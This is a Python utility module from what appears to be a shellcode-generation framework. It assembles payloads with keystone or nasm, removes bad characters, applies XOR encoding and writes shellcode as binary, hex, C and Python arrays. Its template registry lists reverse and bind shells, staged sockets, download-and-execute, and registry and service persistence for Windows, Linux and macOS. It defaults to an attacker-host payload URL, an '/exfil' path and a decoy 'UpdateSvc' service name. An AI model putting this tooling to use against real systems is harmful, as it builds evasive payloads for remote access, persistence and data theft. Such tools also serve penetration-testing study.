"""Arch-independent build utilities shared by x86 and x64 orchestrators.

Extracted from build.py to eliminate the circular import where build_x64.py
imported utilities from build.py. Both orchestrators now import from here.
"""
from __future__ import annotations

import importlib
import json
import os
import pathlib
import re
import shutil
import subprocess
import sys
import tempfile
from dataclasses import dataclass, field
from datetime import UTC, datetime

from .api_database import API_DATABASE, MODULE_LOAD_ORDER, STRUCT_DATABASE
from .payload_templates.base import PayloadTemplate, TemplateConfig
from .schema import Manifest, StringEntry, VariableEntry

# ---------------------------------------------------------------------------
# Build timestamp
# ---------------------------------------------------------------------------


def _build_timestamp() -> str:
    """Return a build timestamp. Reproducible by default (epoch 0).

    Set SOURCE_DATE_EPOCH to a Unix timestamp for a specific date,
    or SOURCE_DATE_EPOCH=now for a wall-clock timestamp.
    """
    epoch = os.environ.get("SOURCE_DATE_EPOCH", "0")
    if epoch.lower() == "now":
        return datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    dt = datetime.fromtimestamp(int(epoch), tz=UTC)
    return dt.strftime("%Y-%m-%d %H:%M:%S")


# ---------------------------------------------------------------------------
# BuildResult
# ---------------------------------------------------------------------------


@dataclass
class BuildResult:
    manifest_path: str
    asm: str
    contract_md: str
    shellcode_bytes: bytes | None = None
    hex_str: str | None = None
    py_bytes: str | None = None
    c_array: str | None = None
    test_harness: str | None = None
    debug_runner: str | None = None
    code_snippet: str | None = None
    layout: object | None = None
    assembler: str | None = None
    asm_errors: list[str] | None = None
    badchar_violations: list[tuple[int, int]] | None = None
    nasm_listing: str | None = None
    symbol_map_json: str | None = None
    symbol_map_txt: str | None = None
    stack_layout_json: str | None = None
    checkpoints_json: str | None = None
    encoded_bytes: bytes | None = None
    encoder_report: str | None = None
    xor_wrapper: str | None = None


# ---------------------------------------------------------------------------
# Stack layout serialization
# ---------------------------------------------------------------------------


def serialize_stack_layout(layout: object, arch: str) -> str:
    """Serialize a StackLayout or StackLayoutX64 to JSON for WinDbg tooling."""
    slots = layout.all_slots()
    ref_attr = "ebp_ref" if arch == "x86" else "rsp_ref"
    slot_dicts = []
    for s in slots:
        entry = {
            "name": s.name,
            "offset": s.offset,
            "offset_hex": f"0x{s.offset:02x}",
            "size": s.size,
            "category": s.category,
        }
        if hasattr(s, ref_attr):
            entry["ref"] = getattr(s, ref_attr)
        slot_dicts.append(entry)

    obj = {
        "arch": arch,
        "frame_size": layout.frame_size,
        "frame_size_hex": f"0x{layout.frame_size:x}",
        "slots": slot_dicts,
    }
    return json.dumps(obj, indent=2) + "\n"


# ---------------------------------------------------------------------------
# Byte formatting
# ---------------------------------------------------------------------------


def _bytes_to_hex_str(raw: bytes) -> str:
    chunks = [raw[i:i + 16] for i in range(0, len(raw), 16)]
    return "\n".join("".join(f"\\x{b:02x}" for b in chunk) for chunk in chunks)


def _bytes_to_py(raw: bytes) -> str:
    chunks = [raw[i:i + 16] for i in range(0, len(raw), 16)]
    lines = [f'b"{"".join(f"\\x{b:02x}" for b in chunk)}"' for chunk in chunks]
    body = "\n".join(lines)
    return f"shellcode = (\n{body}\n)\n# Length: {len(raw)} bytes"


def _bytes_to_c(raw: bytes) -> str:
    hex_bytes = [f"0x{b:02x}" for b in raw]
    rows = [hex_bytes[i:i + 16] for i in range(0, len(hex_bytes), 16)]
    body = "\n".join("    " + ", ".join(row) + "," for row in rows)
    return f"unsigned char shellcode[] = {{\n{body}\n}};\n// Length: {len(raw)} bytes"


# ---------------------------------------------------------------------------
# File I/O
# ---------------------------------------------------------------------------


def _write_text(path: pathlib.Path, data: str) -> None:
    """Write text files as UTF-8 regardless of the host locale."""
    path.write_text(data, encoding="utf-8")


# ---------------------------------------------------------------------------
# Assembly syntax conversion
# ---------------------------------------------------------------------------


def _strip_comments(asm: str) -> str:
    """Strip both # and ; comments so non-ASCII decoration never reaches the assembler."""
    lines = []
    for line in asm.splitlines():
        line = line.split("#")[0]
        line = line.split(";")[0]
        lines.append(line)
    return "\n".join(lines)


def _to_keystone(asm: str) -> str:
    """Convert emitter Intel syntax to Keystone-compatible syntax.

    Keystone already accepts the emitter's internal format with minimal
    changes:
    - Strip # and ; comments
    - 'jmp short' -> 'jmp' (Keystone infers short encoding)
    - Drop blank-only lines (Keystone chokes on trailing whitespace lines)
    """
    lines = []
    for line in asm.splitlines():
        line = line.split("#")[0]
        line = line.split(";")[0]
        line = line.rstrip()
        line = re.sub(r'\bjmp\s+short\b', 'jmp', line)
        if line.strip():
            lines.append(line)
    return "\n".join(lines)


def _to_nasm(asm: str) -> str:
    """Convert emitter Intel syntax to nasm flat-binary syntax.

    Differences handled:
    - Prepend 'BITS 32' so nasm knows the mode
    - Strip # and ; comments (may contain non-ASCII decoration)
    - 'dword/word/byte ptr [...]' -> 'dword/word/byte [...]'
    - 'fs:[...]' -> '[fs:...]'  (segment register syntax)
    """
    lines = ["BITS 32"]
    for line in asm.splitlines():
        line = line.split("#")[0]
        line = line.split(";")[0]
        line = line.rstrip()
        line = re.sub(r'\bfs:\[', '[fs:', line)
        line = re.sub(r'\b(dword|word|byte)\s+ptr\b', r'\1', line, flags=re.IGNORECASE)
        lines.append(line)
    return "\n".join(lines)


# ---------------------------------------------------------------------------
# Assembler backends
# ---------------------------------------------------------------------------


def _try_assemble_keystone(asm: str) -> tuple[bytes | None, str | None]:
    """Try keystone. Returns (bytes, None) on success or (None, error_msg)."""
    try:
        import keystone
    except ImportError:
        return None, None
    try:
        ks = keystone.Ks(keystone.KS_ARCH_X86, keystone.KS_MODE_32)
        encoding, _ = ks.asm(_strip_comments(asm))
        return bytes(encoding), None
    except Exception as e:
        return None, f"keystone: {e}"


def _get_nasm_version() -> str:
    """Get the NASM version string, or empty if unavailable."""
    try:
        result = subprocess.run(
            ["nasm", "--version"], capture_output=True, text=True,
        )
        m = re.search(r"version\s+([\d.]+)", result.stdout)
        return m.group(1) if m else ""
    except Exception:
        return ""


def _try_assemble_nasm(
    asm: str,
) -> tuple[bytes | None, str | None, str | None]:
    """Try nasm. Returns (bytes, None, listing) on success or (None, error_msg, None)."""
    if not shutil.which("nasm"):
        return None, None, None
    try:
        with tempfile.TemporaryDirectory() as tmpdir:
            src = pathlib.Path(tmpdir) / "shellcode.asm"
            out = pathlib.Path(tmpdir) / "shellcode.bin"
            lst = pathlib.Path(tmpdir) / "shellcode.lst"
            _write_text(src, _to_nasm(asm))
            result = subprocess.run(
                ["nasm", "-f", "bin", "-o", str(out), "-l", str(lst), str(src)],
                capture_output=True,
                text=True,
            )
            if result.returncode != 0:
                return None, f"nasm: {result.stderr.strip()}", None
            listing = lst.read_text(encoding="utf-8") if lst.exists() else None
            return out.read_bytes(), None, listing
    except Exception as e:
        return None, f"nasm: {e}", None


@dataclass
class _AssembleResult:
    """Internal result from the assembler backends."""
    raw: bytes | None = None
    assembler: str | None = None
    errors: list[str] = field(default_factory=list)
    nasm_listing: str | None = None


def _try_assemble(asm: str) -> _AssembleResult:
    """Try keystone, then nasm. Returns assembled bytes and metadata."""
    errors: list[str] = []
    raw, err = _try_assemble_keystone(asm)
    if raw is not None:
        return _AssembleResult(raw=raw, assembler="keystone", errors=errors)
    if err:
        errors.append(err)
    raw, err, listing = _try_assemble_nasm(asm)
    if raw is not None:
        return _AssembleResult(
            raw=raw, assembler="nasm", errors=errors, nasm_listing=listing,
        )
    if err:
        errors.append(err)
    return _AssembleResult(errors=errors)


def _check_badchars(raw: bytes, badchars: set[int]) -> list[str]:
    """Scan assembled shellcode for badchar violations. Returns error messages."""
    violations: list[str] = []
    for i, byte in enumerate(raw):
        if byte in badchars:
            ctx_start = max(0, i - 2)
            ctx_end = min(len(raw), i + 3)
            ctx = raw[ctx_start:ctx_end].hex()
            violations.append(
                f"BADCHAR 0x{byte:02x} at offset {i} (context: {ctx})"
            )
    if violations:
        summary = f"[!] {len(violations)} badchar violation(s) in {len(raw)} bytes"
        return [summary] + violations
    return []


def _call_disp_has_badchar(raw: bytes, badchars: set[int]) -> bool:
    """Return True if any CALL rel32 displacement byte is in badchars."""
    for i in range(len(raw) - 4):
        if raw[i] == 0xe8:
            if any(raw[i + k] in badchars for k in range(1, 5)):
                return True
    return False


@dataclass
class _AlignedAssembleResult:
    """Result from aligned assembly."""
    raw: bytes | None = None
    assembler: str | None = None
    asm: str = ""
    errors: list[str] = field(default_factory=list)
    nasm_listing: str | None = None


def elide_fallthrough_jumps(lines: list[str]) -> list[str]:
    """Remove jmp instructions whose target is the immediately following label.

    NASM encodes a zero-displacement short jump as ``eb 00``, which injects a
    null byte into the shellcode.  This pass drops any ``jmp wf_X`` that is
    immediately followed (ignoring blanks and comments) by the ``wf_X:`` label.

    Labels prefixed ``ckpt_`` are evidence checkpoints consumed by external
    debugger tooling. This pass preserves all labels (it only removes jmp
    instructions), but future optimization passes must not strip ckpt_ labels.
    """
    out: list[str] = []
    i = 0
    while i < len(lines):
        line = lines[i]
        stripped = line.strip()
        m = re.match(r'jmp\s+(wf_\S+)\s*$', stripped)
        if m:
            target_label = m.group(1) + ":"
            j = i + 1
            while j < len(lines) and (not lines[j].strip() or lines[j].strip().startswith(";")):
                j += 1
            if j < len(lines) and lines[j].strip() == target_label:
                i += 1
                continue
        out.append(line)
        i += 1
    return out


def _assemble_aligned(
    asm: str, badchars: set[int], max_nops: int = 64,
) -> _AlignedAssembleResult:
    """Try assembling with 0..max_nops alignment NOPs before main.

    CALL rel32 displacement bytes can land on a forbidden value purely due to
    code layout.  Adding NOP instructions before main shifts every caller in
    main by one byte without moving the callee labels, changing all
    relative displacements by exactly one, so a small linear search finds the
    first clean count.

    Only call-displacement bytes are checked here; content badchars (literal
    bytes in the payload) are handled separately by build().
    """
    _PLACEHOLDER = "; __ALIGNMENT_NOPS__"
    for n in range(max_nops + 1):
        nops = "\n".join("    nop" for _ in range(n)) if n > 0 else ""
        candidate = asm.replace(_PLACEHOLDER, nops, 1)
        result = _try_assemble(candidate)
        if result.raw is None:
            return _AlignedAssembleResult(
                asm=candidate, errors=result.errors,
            )
        if not _call_disp_has_badchar(result.raw, badchars):
            return _AlignedAssembleResult(
                raw=result.raw,
                assembler=result.assembler,
                asm=candidate,
                nasm_listing=result.nasm_listing,
            )
    return _AlignedAssembleResult(
        raw=result.raw,
        assembler=result.assembler,
        asm=candidate,
        nasm_listing=result.nasm_listing,
    )


def _validate_badchars(raw: bytes, badchars: set[int]) -> list[str]:
    """Return diagnostics when assembled bytes contain forbidden values."""
    hits = [(offset, byte) for offset, byte in enumerate(raw) if byte in badchars]
    if not hits:
        return []

    preview = ", ".join(f"0x{offset:04x}=0x{byte:02x}" for offset, byte in hits[:8])
    suffix = "" if len(hits) <= 8 else f" ... ({len(hits)} total)"
    return [f"assembled shellcode contains forbidden bytes: {preview}{suffix}"]


# ---------------------------------------------------------------------------
# Template loading
# ---------------------------------------------------------------------------


def _load_template(name: str) -> PayloadTemplate:
    """Load a payload template by short name."""
    registry = {
        "ir_run_command":  "emitrion.workflow.reference.IRRunCommandTemplate",
        "ir_reverse_shell": "emitrion.workflow.reference.IRReverseShellTemplate",
        "ir_bind_shell":    "emitrion.workflow.reference.IRBindShellTemplate",
        "ir_copy_file":     "emitrion.workflow.reference.IRCopyFileTemplate",
        "ir_copy_then_run": "emitrion.workflow.reference.IRCopyThenRunTemplate",
        "ir_move_then_run": "emitrion.workflow.reference.IRMoveThenRunTemplate",
        "ir_check_path":    "emitrion.workflow.reference.IRCheckPathTemplate",
        "ir_move_file":     "emitrion.workflow.reference.IRMoveFileTemplate",
        "ir_get_username":  "emitrion.workflow.reference.IRGetUsernameTemplate",
        "ir_http_download": "emitrion.workflow.reference.IRHttpDownloadTemplate",
        "ir_copy_to_userdir": "emitrion.workflow.reference.IRCopyToUserdirTemplate",
        "ir_copy_to_userdir_ex": "emitrion.workflow.reference.IRCopyToUserdirExTemplate",
        "ir_move_to_userdir": "emitrion.workflow.reference.IRMoveToUserdirTemplate",
        "ir_http_download_to_userdir": "emitrion.workflow.reference.IRHttpDownloadToUserdirTemplate",
        "ir_url_download":        "emitrion.workflow.reference.IRUrlDownloadTemplate",
        "ir_url_download_to_userdir": "emitrion.workflow.reference.IRUrlDownloadToUserdirTemplate",
        "ir_registry_persistence": "emitrion.workflow.reference.IRRegistryPersistenceTemplate",
        "ir_create_process":   "emitrion.workflow.reference.IRCreateProcessTemplate",
        "ir_service_persist":  "emitrion.workflow.reference.IRServicePersistTemplate",

        "ir_messagebox":       "emitrion.workflow.reference.IRMessageBoxTemplate",
        "ir_file_write":       "emitrion.workflow.reference.IRFileWriteTemplate",
        "ir_folder_path_exec": "emitrion.workflow.reference.IRFolderPathExecTemplate",
        "ir_profile_dir_exec": "emitrion.workflow.reference.IRProfileDirExecTemplate",
        "ir_staged_socket":    "emitrion.workflow.reference.IRStagedSocketTemplate",
        "ir_download_persist": "emitrion.workflow.reference.IRDownloadPersistTemplate",

        "ir_linux_execve_shell":  "emitrion.workflow.linux_reference.IRLinuxExecveShellTemplate",
        "ir_linux_reverse_shell": "emitrion.workflow.linux_reference.IRLinuxReverseShellTemplate",
        "ir_linux_bind_shell":    "emitrion.workflow.linux_reference.IRLinuxBindShellTemplate",
        "ir_linux_staged_socket": "emitrion.workflow.linux_reference.IRLinuxStagedSocketTemplate",
        "ir_linux_exec_command":  "emitrion.workflow.linux_reference.IRLinuxExecCommandTemplate",
        "ir_linux_file_write":    "emitrion.workflow.linux_reference.IRLinuxFileWriteTemplate",

        "ir_url_download_move_exec": "emitrion.workflow.reference.IRUrlDownloadMoveExecTemplate",
        "ir_copy_userprofile_exec": "emitrion.workflow.reference.IRCopyUserprofileExecTemplate",

        "ir_macos_execve_shell":  "emitrion.workflow.macos_reference.IRMacOSExecveShellTemplate",
        "ir_macos_reverse_shell": "emitrion.workflow.macos_reference.IRMacOSReverseShellTemplate",
        "ir_macos_bind_shell":    "emitrion.workflow.macos_reference.IRMacOSBindShellTemplate",
        "ir_macos_exec_command":  "emitrion.workflow.macos_reference.IRMacOSExecCommandTemplate",
        "ir_macos_file_write":    "emitrion.workflow.macos_reference.IRMacOSFileWriteTemplate",
    }
    if name not in registry:
        raise ValueError(
            f"Unknown template: '{name}'. Available: {sorted(registry.keys())}"
        )
    module_path, cls_name = registry[name].rsplit(".", 1)
    mod = importlib.import_module(module_path)
    cls = getattr(mod, cls_name)
    return cls()


# ---------------------------------------------------------------------------
# CLI override precedence
# ---------------------------------------------------------------------------

_CONFIG_TO_LABELS: dict[str, list[str]] = {
    "command": ["cmd"],
    "src_path": ["src_path"],
    "dst_path": ["dst_path", "check_path"],
    "url": ["url"],
    "url_path": ["url_path"],
    "lhost": ["exfil_host"],
    "process_name": ["process_name"],
    "service_name": ["service_name", "reg_value_name"],
}


def _apply_config_overrides(manifest: Manifest, config: TemplateConfig) -> Manifest:
    """Apply non-None config overrides to manifest strings, then backfill
    any still-None config fields from the manifest.

    Must run before build_layout() because changed string lengths affect
    slot sizes.  Mutates config in place (backfill) and returns a new
    Manifest when any string value changed.
    """
    label_to_field: dict[str, str] = {}
    for field_name, labels in _CONFIG_TO_LABELS.items():
        for label in labels:
            label_to_field[label] = field_name

    overrides: dict[str, str] = {}
    for field_name, labels in _CONFIG_TO_LABELS.items():
        val = getattr(config, field_name)
        if val is not None:
            for label in labels:
                overrides[label] = val

    changed = False
    new_strings: list[StringEntry] = []
    for entry in manifest.strings:
        if entry.label in overrides and overrides[entry.label] != entry.value:
            new_strings.append(StringEntry(
                label=entry.label,
                value=overrides[entry.label],
                method=entry.method,
                dest=entry.dest,
            ))
            changed = True
        else:
            new_strings.append(entry)

    for entry in new_strings:
        field_name = label_to_field.get(entry.label)
        if field_name is not None and getattr(config, field_name) is None:
            setattr(config, field_name, entry.value)

    if config.command is None:
        config.command = "cmd.exe"
    if config.src_path is None:
        config.src_path = "C:\\source.txt"
    if config.dst_path is None:
        config.dst_path = "C:\\dest.txt"
    if config.url is None:
        config.url = f"http://{config.lhost}:{config.lport}/payload.exe"
    if config.url_path is None:
        config.url_path = "/exfil"
    if config.process_name is None:
        config.process_name = "target.exe"
    if config.service_name is None:
        config.service_name = "UpdateSvc"

    if not changed:
        return manifest

    return Manifest(
        badchars=manifest.badchars,
        functions=list(manifest.functions),
        strings=new_strings,
        variables=list(manifest.variables),
        template=manifest.template,
        arch=manifest.arch,
        os=manifest.os,
    )


# ---------------------------------------------------------------------------
# Auto-derive template requirements
# ---------------------------------------------------------------------------


def _merge_template_requirements(
    manifest: Manifest,
    template: PayloadTemplate,
    config: TemplateConfig,
) -> Manifest:
    """Probe the template to discover slot references, then return a new
    Manifest with any missing API functions auto-added.

    Classification of each probed slot name:
      - In API_DATABASE         -> function (auto-add if missing)
      - In STRUCT_DATABASE      -> structure (auto-derived from functions)
      - In MODULE_LOAD_ORDER    -> module base (auto-derived from functions)
      - Matches a manifest string label or variable -> already present
      - Otherwise               -> ignored (optional probe or manifest error)

    Variables are not auto-added because the probe cannot distinguish
    required variables from optional slot lookups guarded by try/except.
    Variables must be declared in the manifest YAML.

    Non-kernel32 functions trigger automatic addition of LoadLibraryA.
    """
    probed = template.probe_slots(config)

    existing_funcs = set(manifest.functions)
    existing_vars = {v.name for v in manifest.variables}
    string_labels = {e.label for e in manifest.strings}
    dll_names = {m.dll for m in MODULE_LOAD_ORDER}

    new_funcs: list[str] = []
    new_vars: list[VariableEntry] = []
    new_strings: list[StringEntry] = []

    from emitrion.workflow.reference import WorkflowTemplate
    auto_add_vars = isinstance(template, WorkflowTemplate)

    if auto_add_vars:
        ir_strings = template.probe_strings(config)
        for label, value in ir_strings.items():
            if label not in string_labels:
                new_strings.append(StringEntry(
                    label=label, value=value, method="mov",
                ))
                string_labels.add(label)

    ir_struct_names: set[str] = set()
    if auto_add_vars:
        ir_struct_names = set(template.probe_structs(config).keys())

    for name in probed:
        if name in existing_funcs or name in existing_vars or name in string_labels:
            continue
        if name in STRUCT_DATABASE or name in dll_names:
            continue
        if name in ir_struct_names:
            continue
        if name in API_DATABASE:
            new_funcs.append(name)
            existing_funcs.add(name)
        elif auto_add_vars:
            new_vars.append(VariableEntry(name=name))
            existing_vars.add(name)

    all_funcs = list(manifest.functions) + new_funcs
    needs_loadlib = any(
        API_DATABASE[f].module != "kernel32.dll"
        for f in all_funcs
        if f in API_DATABASE
    )
    if needs_loadlib and "LoadLibraryA" not in existing_funcs:
        new_funcs.insert(0, "LoadLibraryA")
    if needs_loadlib and "GetProcAddress" not in existing_funcs:
        new_funcs.insert(0, "GetProcAddress")

    if not new_funcs and not new_vars and not new_strings:
        return manifest

    return Manifest(
        badchars=manifest.badchars,
        functions=list(manifest.functions) + new_funcs,
        strings=manifest.strings + new_strings,
        variables=list(manifest.variables) + new_vars,
        template=manifest.template,
        arch=manifest.arch,
        os=manifest.os,
    )


# ---------------------------------------------------------------------------
# XOR wrapper (delegates to build_x64)
# ---------------------------------------------------------------------------


def _generate_xor_wrapper(arch: str, badchars: set[int]) -> str:
    from .build_x64 import generate_xor_wrapper
    return generate_xor_wrapper(arch=arch, badchars=badchars)


# ---------------------------------------------------------------------------
# Output writing
# ---------------------------------------------------------------------------


def write_outputs(result: BuildResult, out_dir: str) -> None:
    """Write all build outputs to out_dir."""
    base = pathlib.Path(out_dir)
    (base / "asm").mkdir(parents=True, exist_ok=True)
    (base / "Documentation").mkdir(parents=True, exist_ok=True)

    _write_text(base / "asm" / "generated.asm", result.asm)
    _write_text(base / "asm" / "debug_runner.py", result.debug_runner)
    if result.code_snippet:
        _write_text(base / "asm" / "code_snippet.py", result.code_snippet)
    _write_text(base / "Documentation" / "contract.md", result.contract_md)

    if result.nasm_listing:
        _write_text(base / "asm" / "listing.lst", result.nasm_listing)
    if result.symbol_map_json:
        _write_text(base / "asm" / "symbols.json", result.symbol_map_json)
    if result.symbol_map_txt:
        _write_text(base / "asm" / "symbols.txt", result.symbol_map_txt)
    if result.stack_layout_json:
        _write_text(base / "asm" / "stack_layout.json", result.stack_layout_json)
    if result.checkpoints_json:
        _write_text(base / "asm" / "checkpoints.json", result.checkpoints_json)

    if result.shellcode_bytes:
        (base / "bin").mkdir(parents=True, exist_ok=True)
        (base / "bin" / "shellcode.bin").write_bytes(result.shellcode_bytes)
        _write_text(base / "bin" / "shellcode.hex", result.hex_str or "")
        _write_text(base / "bin" / "shellcode.py", result.py_bytes or "")
        _write_text(base / "bin" / "shellcode.c", result.c_array or "")
        if result.test_harness:
            _write_text(base / "bin" / "test_harness.py", result.test_harness)
    else:
        for name in (
            "shellcode.bin",
            "shellcode.hex",
            "shellcode.py",
            "shellcode.c",
            "test_harness.py",
        ):
            (base / "bin" / name).unlink(missing_ok=True)

    if result.encoded_bytes:
        (base / "bin").mkdir(parents=True, exist_ok=True)
        (base / "bin" / "shellcode_encoded.bin").write_bytes(result.encoded_bytes)
        _write_text(base / "bin" / "shellcode_encoded.hex", _bytes_to_hex_str(result.encoded_bytes) or "")
        _write_text(base / "bin" / "shellcode_encoded.py", _bytes_to_py(result.encoded_bytes) or "")
        _write_text(base / "bin" / "shellcode_encoded.c", _bytes_to_c(result.encoded_bytes) or "")
    else:
        for name in (
            "shellcode_encoded.bin",
            "shellcode_encoded.hex",
            "shellcode_encoded.py",
            "shellcode_encoded.c",
        ):
            (base / "bin" / name).unlink(missing_ok=True)

    if result.encoder_report:
        _write_text(base / "Documentation" / "encoder_report.txt", result.encoder_report)
    else:
        (base / "Documentation" / "encoder_report.txt").unlink(missing_ok=True)

    if result.xor_wrapper:
        (base / "bin").mkdir(parents=True, exist_ok=True)
        _write_text(base / "bin" / "xor_wrapper.py", result.xor_wrapper)
    else:
        (base / "bin" / "xor_wrapper.py").unlink(missing_ok=True)


# ---------------------------------------------------------------------------
# CLI helpers
# ---------------------------------------------------------------------------


def _resolve_lhost(lhost: str) -> str:
    """Return an IPv4 address for lhost.

    Accepts either a dotted-decimal address or a network interface name
    (e.g. tun0, eth0).  Raises SystemExit with a clear message on failure.
    """
    import socket as _socket

    try:
        _socket.inet_pton(_socket.AF_INET, lhost)
        return lhost
    except OSError:
        pass

    try:
        import fcntl
        import struct
        import sys as _sys
        _SIOCGIFADDR = 0xc0206921 if _sys.platform == "darwin" else 0x8915
        with _socket.socket(_socket.AF_INET, _socket.SOCK_DGRAM) as _s:
            ifreq = struct.pack("256s", lhost[:15].encode())
            result = fcntl.ioctl(_s.fileno(), _SIOCGIFADDR, ifreq)
            ip_bytes = result[20:24] if _sys.platform != "darwin" else result[4:8]
            return _socket.inet_ntoa(ip_bytes)
    except ImportError:
        pass
    except OSError as exc:
        print(f"[-] --lhost {lhost!r}: interface not found or has no IPv4 address ({exc})", file=sys.stderr)
        sys.exit(1)

    print(f"[-] --lhost {lhost!r}: not a valid IPv4 address and interface lookup not supported on this platform", file=sys.stderr)
    sys.exit(1)
